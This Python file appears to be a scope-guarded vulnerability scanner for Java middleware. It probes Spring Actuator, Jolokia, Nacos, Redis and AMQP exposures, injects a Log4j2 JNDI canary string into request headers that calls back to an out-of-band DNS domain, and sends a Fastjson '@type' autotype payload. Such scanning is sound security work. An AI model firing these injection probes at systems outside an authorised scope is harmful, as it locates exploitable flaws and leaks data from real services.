#!/usr/bin/env python3
"""
middleware_probe.py - Non-Destructive Java/Middleware & Service Configuration Exposure Auditor
==================================================================================================
Performs read-only & non-destructive oracle probes for enterprise middleware & services:
  - Spring Boot Actuator (/actuator, /actuator/env, /actuator/mappings, /actuator/gateway/routes, /actuator/heapdump)
  - Nacos configuration/auth paths (/nacos/v1/auth/users), Jolokia (/jolokia/version), Swagger (/v3/api-docs)
  - Shiro rememberMe header parsing oracle (benign deleteMe confirmation only)
  - Fastjson/Jackson error disclosure & autotype parser oracle probes across configurable endpoints
  - Log4j2 JNDI OAST canary header probe (strictly non-destructive DNS callback when oob_domain set; tracked separately from verified exposures)
  - Read-only TCP banner checks for Redis (:6379) & AMQP (:5672) when target host is authorized
"""

import argparse
import base64
import ipaddress
import json
import os
import socket
import ssl
import sys
import urllib.error
import urllib.request


def _locate_common_dir() -> str:
    candidates = []
    skill_dir = (os.environ.get("ARTEX_SKILL_DIR") or "").strip()
    if skill_dir:
        candidates.append(os.path.join(skill_dir, "_common"))
    candidates.append(os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "_common")))
    skills_path = (os.environ.get("ARTEX_SKILLS_PATH") or "").strip()
    if skills_path:
        candidates.append(os.path.join(skills_path, "_common"))
    for cand in candidates:
        if os.path.isdir(cand):
            return cand
    return candidates[0]


_COMMON_DIR = _locate_common_dir()
if _COMMON_DIR not in sys.path:
    sys.path.insert(0, _COMMON_DIR)
from artex_guard import (  # noqa: E402
    allow_internal_targets as _guard_allow_internal,
    check_ssrf_host as _guard_host,
    default_user_agent as _default_ua,
    enforce_program_profile as _enforce_program_profile,
    guarded_urlopen as _guarded_urlopen,
)


COMMON_PATHS = [
    ("spring_actuator_root", "/actuator"),
    ("spring_actuator_env", "/actuator/env"),
    ("spring_actuator_mappings", "/actuator/mappings"),
    ("spring_actuator_gateway_routes", "/actuator/gateway/routes"),
    ("spring_heapdump_head", "/actuator/heapdump"),
    ("jolokia_version", "/jolokia/version"),
    ("nacos_auth_users", "/nacos/v1/auth/users?pageNo=1&pageSize=5"),
    ("swagger_api_docs", "/v3/api-docs"),
]


def _scaled_timeout(base: float) -> float:
    raw = (os.environ.get("ARTEX_TIMEOUT_SCALE") or "").strip()
    try:
        scale = float(raw) if raw else 1.0
    except ValueError:
        scale = 1.0
    return max(0.2, base * max(0.1, scale))


def _truncate_limit(default_limit: int) -> int:
    raw = (os.environ.get("ARTEX_TRUNCATE_LIMIT") or "").strip()
    if not raw:
        return default_limit
    try:
        return int(raw)
    except ValueError:
        return default_limit


def _read_body_bytes(resp, default_limit: int) -> str:
    lim = _truncate_limit(default_limit)
    raw = resp.read() if lim <= 0 else resp.read(lim)
    return raw.decode("utf-8", errors="replace")


def _truncate_text(text: str, default_limit: int) -> str:
    lim = _truncate_limit(default_limit)
    if lim <= 0:
        return text
    return text[:lim]


def _ctx(insecure: bool = False) -> ssl.SSLContext:
    c = ssl.create_default_context()
    if insecure or (os.environ.get("ARTEX_INSECURE_TLS") or "").strip() == "1":
        c.check_hostname = False
        c.verify_mode = ssl.CERT_NONE
    return c


def _format_url_host(host: str) -> str:
    h = (host or "").strip()
    if h.startswith("[") and h.endswith("]"):
        return h
    try:
        ip_obj = ipaddress.ip_address(h.split("%", 1)[0])
        if isinstance(ip_obj, ipaddress.IPv6Address):
            return f"[{h}]"
    except ValueError:
        if ":" in h:
            return f"[{h}]"
    return h


def _host_allowed(host: str, port: int = 80, scheme: str = "tcp") -> tuple[bool, str]:
    clean_host = (host or "").strip().strip("[]")
    if not clean_host:
        return False, "empty host"
    try:
        allow_internal = _guard_allow_internal()
        _guard_host(clean_host, allow_internal=allow_internal)
        _enforce_program_profile(
            f"{scheme}://{_format_url_host(clean_host)}:{int(port)}/",
            method="GET",
            allowed_schemes={"tcp", "http", "https"},
            allow_internal=allow_internal,
        )
        return True, ""
    except Exception as exc:
        return False, str(exc)


def _probe_request(
    url: str,
    method: str = "GET",
    headers: dict | None = None,
    body: bytes | None = None,
    max_bytes: int = 16384,
    insecure: bool = False,
) -> tuple[int, str, str, str]:
    allow_internal = _guard_allow_internal()
    try:
        _enforce_program_profile(url, method=method, allow_internal=allow_internal)
    except Exception as exc:
        return 0, "", "", str(exc)
    hdrs = {"User-Agent": _default_ua()}
    if headers:
        hdrs.update(headers)
    req = urllib.request.Request(url, data=body, method=method, headers=hdrs)
    eff_timeout = _scaled_timeout(5.0)
    try:
        with _guarded_urlopen(
            req,
            timeout=eff_timeout,
            context=_ctx(insecure=insecure) if url.startswith("https://") else None,
            method=method,
            allow_internal=allow_internal,
        ) as resp:
            ctype = str(resp.headers.get("Content-Type") or "")
            raw = resp.read(max_bytes) if max_bytes > 0 else _read_body_bytes(resp, 16384).encode("utf-8", errors="replace")
            if isinstance(raw, bytes):
                txt = raw.decode("utf-8", errors="replace")
            else:
                txt = str(raw)
            return resp.status, str(resp.headers.get_all("Set-Cookie") or ""), txt, ctype
    except urllib.error.HTTPError as e:
        txt = _read_body_bytes(e, 8192)
        ctype = str(e.headers.get("Content-Type") or "") if e.headers else ""
        return e.code, str(e.headers.get_all("Set-Cookie") or "") if e.headers else "", txt, ctype
    except Exception as exc:
        return 0, "", "", str(exc)


def probe_http_exposures(
    base_url: str,
    oob_domain: str = "",
    dry_run: bool = False,
    json_endpoints: list[str] | None = None,
    insecure: bool = False,
    _dispatched_out: list[dict] | None = None,
) -> list[dict]:
    base = base_url.rstrip("/")
    findings = []
    for name, path in COMMON_PATHS:
        url = base + path
        if "heapdump" in name:
            # Bounded GET probe (Range: bytes=0-511) since many Spring servers reject HEAD 405 or return catch-all 200 HTML
            status, _, body, ctype = _probe_request(
                url,
                method="GET",
                headers={"Range": "bytes=0-511"},
                max_bytes=512,
                insecure=insecure,
            )
            is_heapdump = status in (200, 206) and (
                "JAVA PROFILE" in body
                or "application/octet-stream" in ctype.lower()
                or "x-hprof" in ctype.lower()
            )
            if is_heapdump:
                findings.append({
                    "check": name,
                    "url": url,
                    "status": status,
                    "severity": "HIGH",
                })
            continue

        status, _, body, _ = _probe_request(url, method="GET", max_bytes=0, insecure=insecure)
        if status == 200 and any(k in body for k in ('"beans"', '"propertySources"', '"contexts"', '"_links"', '"openapi"', '"username"', '"agent"', '"route_id"')):
            findings.append({
                "check": name,
                "url": url,
                "status": status,
                "severity": "HIGH" if "env" in name or "nacos" in name or "gateway" in name or "jolokia" in name else "MEDIUM",
            })

    # Safe Shiro rememberMe=deleteMe configuration signal
    dummy_cookie = "rememberMe=" + base64.b64encode(b"artex-shiro-probe-16").decode("ascii")
    _, sc, _, _ = _probe_request(base + "/", method="GET", headers={"Cookie": dummy_cookie}, insecure=insecure)
    if "rememberme=deleteme" in sc.lower():
        findings.append({"check": "shiro_rememberme_enabled", "url": base + "/", "severity": "INFO", "detail": "Set-Cookie rememberMe=deleteMe observed"})

    if not dry_run:
        # Safe Fastjson/Jackson polymorphic @type error oracle probe across root + configurable JSON endpoints
        fj_payload = json.dumps({"@type": "java.lang.AutoCloseable", "artex_probe": 1}).encode("utf-8")
        cand_eps = list(dict.fromkeys(["/"] + [str(ep) for ep in (json_endpoints or ["/api/json", "/api", "/login"]) if str(ep).strip()]))
        for ep in cand_eps:
            ep_norm = ep if ep.startswith("/") else "/" + ep
            target_ep = base + ep_norm
            f_status, _, f_body, _ = _probe_request(
                target_ep,
                method="POST",
                headers={"Content-Type": "application/json"},
                body=fj_payload,
                insecure=insecure,
            )
            low_b = f_body.lower()
            if f_status > 0 and any(tok in low_b for tok in ("fastjson", "autotype is not support", "com.alibaba.fastjson", "invalidtypeidexception", "com.fasterxml.jackson.databind")):
                findings.append({
                    "check": "json_polymorphic_deser_oracle",
                    "url": target_ep,
                    "status": f_status,
                    "severity": "MEDIUM",
                    "detail": _truncate_text(f_body, 240),
                })
                break

        # Non-destructive Log4j2 JNDI OAST canary (logged in oob_canaries_dispatched, NOT http_exposures, until OOB hit confirmed)
        if oob_domain:
            canary = "${jndi:dns://" + oob_domain.strip() + "/artex-log4j-canary}"
            _probe_request(base + "/", method="GET", headers={"X-Api-Version": canary, "Referer": canary, "User-Agent": canary}, insecure=insecure)
            if _dispatched_out is not None:
                _dispatched_out.append({
                    "check": "log4j_jndi_canary_dispatched",
                    "url": base + "/",
                    "oob_domain": oob_domain.strip(),
                    "verified": False,
                    "note": "Canary dispatched; verify DNS/LDAP callback on OAST listener before reporting.",
                })
    return findings


def probe_redis_unauth(host: str, port: int = 6379) -> dict:
    allowed, reason = _host_allowed(host, port=port, scheme="tcp")
    if not allowed:
        return {"port": port, "service": "redis", "skipped": True, "reason": reason}
    conn_host = host.strip().strip("[]")
    try:
        with socket.create_connection((conn_host, port), timeout=_scaled_timeout(3.0)) as s:
            s.sendall(b"*1\r\n$4\r\nPING\r\n")
            data = s.recv(512).decode("utf-8", errors="replace")
            if "+PONG" in data:
                return {"port": port, "service": "redis", "unauth_pong": True, "severity": "CRITICAL"}
            return {"port": port, "service": "redis", "unauth_pong": False, "reply": _truncate_text(data, 80)}
    except Exception as e:
        return {"port": port, "service": "redis", "reachable": False, "error": str(e)}


def probe_amqp_unauth(host: str, port: int = 5672) -> dict:
    """Send AMQP 0-9-1 protocol header to detect RabbitMQ/AMQP service banner and SASL mechanisms."""
    allowed, reason = _host_allowed(host, port=port, scheme="tcp")
    if not allowed:
        return {"port": port, "service": "amqp", "skipped": True, "reason": reason}
    conn_host = host.strip().strip("[]")
    try:
        with socket.create_connection((conn_host, port), timeout=_scaled_timeout(3.0)) as s:
            s.sendall(b"AMQP\x00\x00\x09\x01")
            data = s.recv(1024)
            txt = data.decode("latin-1", errors="replace")
            if data.startswith(b"AMQP") or "RabbitMQ" in txt or "Connection.Start" in txt or len(data) > 12:
                return {"port": port, "service": "amqp", "reachable": True, "banner": _truncate_text(txt, 160), "severity": "INFO"}
            return {"port": port, "service": "amqp", "reachable": True, "bytes": len(data)}
    except Exception as e:
        return {"port": port, "service": "amqp", "reachable": False, "error": str(e)}


def main() -> int:
    ap = argparse.ArgumentParser(description="ARTEX Java/Middleware & Service Exposure Auditor")
    ap.add_argument("--config-json", default="")
    ap.add_argument("--url", default="")
    ap.add_argument("--host", default="")
    ap.add_argument("--check-redis", action="store_true")
    ap.add_argument("--check-amqp", action="store_true")
    ap.add_argument("--probe-amqp", action="store_true")
    ap.add_argument("--oob-domain", default="")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--exploitation-mode", default="")
    ap.add_argument("--insecure", action="store_true")
    args = ap.parse_args()

    try:
        if args.config_json:
            if os.path.isfile(args.config_json):
                with open(args.config_json, "r", encoding="utf-8", errors="replace") as cf:
                    cfg = json.loads(cf.read() or "{}")
            else:
                cfg = json.loads(args.config_json)
        else:
            raw_stdin = sys.stdin.buffer.read().decode("utf-8", errors="replace")
            cfg = json.loads(raw_stdin or "{}")
    except Exception as exc:
        print(json.dumps({"status": "error", "error": f"invalid config JSON: {exc}"}))
        return 1

    if args.url:
        cfg["url"] = args.url
    if args.host:
        cfg["host"] = args.host
    if args.check_redis:
        cfg["check_redis"] = True
    if args.check_amqp or args.probe_amqp:
        cfg["check_amqp"] = True
        cfg["probe_amqp"] = True
    if args.oob_domain:
        cfg["oob_domain"] = args.oob_domain
    if args.dry_run:
        cfg["dry_run"] = True
    if args.exploitation_mode:
        cfg["exploitation_mode"] = args.exploitation_mode
    if args.insecure:
        cfg["insecure"] = True

    mode = str(cfg.get("exploitation_mode") or "non_destructive").strip().lower()
    dry_run = bool(cfg.get("dry_run", False)) or mode == "dry_run"
    insecure = bool(cfg.get("insecure", False))

    url = str(cfg.get("url") or "").strip()
    host = str(cfg.get("host") or "").strip()
    oob = str(cfg.get("oob_domain") or "").strip()
    check_amqp = bool(cfg.get("check_amqp") or cfg.get("probe_amqp"))
    json_eps = cfg.get("json_endpoints") if isinstance(cfg.get("json_endpoints"), list) else None

    dispatched_oob: list[dict] = []
    http_exposures = (
        probe_http_exposures(
            url,
            oob_domain=oob,
            dry_run=dry_run,
            json_endpoints=json_eps,
            insecure=insecure,
            _dispatched_out=dispatched_oob,
        )
        if url
        else []
    )
    res = {
        "status": "completed",
        "exploitation_mode": mode,
        "dry_run": dry_run,
        "http_exposures": http_exposures,
        "oob_canaries_dispatched": dispatched_oob,
        "redis_check": probe_redis_unauth(host, int(cfg.get("redis_port") or 6379)) if (cfg.get("check_redis") and host and not dry_run) else {},
        "amqp_check": probe_amqp_unauth(host, int(cfg.get("amqp_port") or 5672)) if (check_amqp and host and not dry_run) else {},
    }
    print(json.dumps(res, indent=2, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
